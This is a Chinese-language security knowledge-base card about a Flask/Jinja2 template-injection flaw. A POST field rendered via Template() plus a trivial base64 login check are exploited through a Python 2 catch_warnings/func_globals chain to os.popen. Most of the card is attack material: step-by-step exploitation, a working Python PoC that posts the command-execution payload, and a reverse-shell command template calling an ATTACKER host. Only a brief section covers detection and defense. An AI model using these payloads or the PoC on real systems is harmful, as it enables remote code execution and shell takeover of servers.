---
id: web-python-ssti-flask-template-post-field-catch-warnings-func-globals-popen
title: Flask 路由把 POST 字段交 Template 渲染：登录校验只比 username 与 base64(password)，Python2 子类循环匹配 catch_warnings 经 func_globals 取 os.popen 执行命令
type: scenario
domain: web
path: web/python/ssti
technique: flask-template-post-field-catch-warnings-func-globals-popen
tags:
- python
- jinja2
- flask
- ssti
- rce
- subclasses
- func-globals
- python2
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1499
  verified_at: '2026-12-22T02:41:39+08:00'
  notes: 已对照原文（纯文本，外链图未落盘）核对：/auth/test POST 字段交 Template 渲染、valid_login 仅校验 username 与 base64(password)、catch_warnings 子类循环经 func_globals linecache.__dict__.os.popen 执行并 decode(base64) 的 payload 与原文流量/exp 一致；原文 exp 中 username/password 的 base64 方向与流量相反已如实标注为笔误；卡内删除了原文 exp 中的示例用户名取值，改为占位。原文无版本与 CVE，未设 affected_versions 且 cve=[]；dedup 判 new（既有卡为 Cookie 拼接 from_string、404 URL、pickle 反序列化等不同入口/链）；未在真实环境复测。
url: /docs/web/python/ssti/web-python-ssti-flask-template-post-field-catch-warnings-func-globals-popen/
draft: false
kb_aliases:
- Flask Template POST 字段 SSTI
- catch_warnings func_globals
- linecache.__dict__ os popen
- valid_login base64 绕过
- Python2 Jinja2 子类循环
---

## 一句话结论

Flask 应用把路由收到的用户输入（POST 字段）直接交给 `Template(...)` 渲染成 HTML 时即构成 Jinja2 SSTI；用 `{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.func_globals['linecache'].__dict__['os'].popen(cmd).read() }}{% endif %}{% endfor %}` 在 Python2 环境执行任意命令；该路由的 `valid_login` 只校验 username 与 base64 编码后的 password 是否对应，任选一对满足编码关系即可通过，登录校验形同虚设。

## 原理

- `Template(用户输入).render()` / `render_template_string` 把输入当 Jinja2 模板源码编译；`{{ expr }}` 表达式与 `{% ... %}` 语句块都会在服务端求值，模板可控即可调用任意 Python 对象。
- 子类链：`[]` 是 list 实例 → `.__class__` 得 list → `.__base__` 得 object → `.__subclasses__()` 返回当前解释器已加载的全部直接子类；用 `{% for %}`/`{% if c.__name__=='catch_warnings' %}` 按类名匹配 `warnings.catch_warnings`，避免硬编码索引随环境变化。
- 取 os：Python2 中函数对象带 `func_globals`（Python3 为 `__globals__`）；`catch_warnings.__init__.func_globals` 是 warnings 模块全局命名空间，其中 `linecache` 模块对象的 `__dict__` 里有 `os`（warnings 模块 import 过 linecache，linecache 又 import os），拿到 `os.popen(cmd).read()` 即执行命令并回显。
- 登录校验：`valid_login` 只是判断 username 与“base64 编码后的 password”是否相等（不是查库比对真实口令）。抓到的一条流量为 `username=d2hvYW1p&password=whoami`（d2hvYW1p 正是 whoami 的 base64），即两边互为 base64 编码即可通过；原文 exp 中 username 与 base64(password) 的书写方向与抓到的流量相反，属作者笔误，按流量方向构造即可。
- 命令字符串在 payload 里先 base64 编码、模板内 `.decode("base64")` 还原后交给 popen，避开引号/空格与参数层的破坏；反弹 shell 命令形如 `bash -c 'bash -i &>/dev/tcp/ATTACKER/PORT 0>&1'`。

## 触发条件

- Flask（或 Jinja2）应用把请求参数（POST 字段/路径参数）直接拼进 `Template()`/`render_template_string`，或模板文件内容可被攻击者改写；
- 未启用 SandboxedEnvironment（或沙箱可绕）；
- Python2 环境可直接用 `func_globals`；Python3 需改 `__globals__`/`__builtins__` 链；
- 路由自带登录校验但逻辑平凡（如 username 与 base64(password) 的编码等价判断）。

## 利用步骤

1. 抓包/读源码确认路由（如 `/auth/test`）把用户输入交给 Template 渲染，并看清字段名（原文为 `x`）。
2. 确认 `valid_login` 逻辑，构造一对满足编码关系的 username/password（如 username=`d2hvYW1p`、password=`whoami`）。
3. 提交 `{{7*7}}` 或子类 for/if 模板 payload 验证求值。
4. 构造执行命令的 payload：`{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.func_globals['linecache'].__dict__['os'].popen(CMD).read() }}{% endif %}{% endfor %}`。
5. 若需交互 shell，把 `bash -i` 反连命令 base64 后写进 CMD（模板内 decode），或直接回显命令输出取 flag。

## PoC

```python
import base64, requests

def ssti(host, port, cmd):
    url = f"http://{host}:{port}/auth/test"
    b64cmd = base64.b64encode(cmd.encode()).decode().replace("\n", "")
    payload = ("{% for c in [].__class__.__base__.__subclasses__() %}"
               "{% if c.__name__ =='catch_warnings' %}"
               "{{c.__init__.func_globals['linecache'].__dict__['os'].popen(\""
               + b64cmd + "\".decode('base64')).read()}}{% endif %}{% endfor %}")
    username = "d2hvYW1p"           # = base64("whoami")，满足 valid_login 的编码关系
    data = {"x": payload, "username": username, "password": "whoami"}
    return requests.post(url, data=data, timeout=5).content

# print(ssti("target", 80, "id"))
```

原文 exp 的 POST 字段为 `{"x":payload,"username":<某值>,"password":base64.b64encode(<某值>)}`（方向与流量相反，以实际校验方向为准）。

## 变体与关联

- 关联：[[web-python-ssti-jinja2-subclass-loop-name-match-no-index]]（同类 for/if 按 `__name__` 匹配子类免下标；该卡用 `_wrap_close` + `__globals__` 并针对 WAF 禁数字）、[[web-python-ssti-jinja2-subclasses-index-rce]]（枚举索引取 Popen）、[[web-python-ssti-jinja2-from-string-base64-cookie-concat-rce]]（`Template.from_string` 拼接 base64 Cookie 输入的 catch_warnings 链）。
- 变体：Python3 下把 `func_globals` 换成 `__globals__`，或经 `__init__.__globals__['__builtins__'].eval("__import__('os').popen(...).read()")`；匹配名也可换 `_wrap_close`/`Popen`。
- 关联（入口侧）：另有一处上传可 `../` 穿越覆盖被 `/hello` 渲染的 `test.txt` 的路径，但原文未取得登录成功、未给出完整利用实证，不在本卡范围。

## 检测与防御

- 防御：禁止用户输入进入模板源码（用模板变量传值而非拼接模板）；启用 Jinja2 SandboxedEnvironment 并拦截 `__subclasses__`/`__globals__`/`func_globals`；登录校验走真实凭据校验。
- 检测：请求体/参数中 `{% for`、`__class__`、`__subclasses__`、`catch_warnings`、`func_globals`、`os.popen` 等特征；模板渲染接口响应出现命令输出或类名。
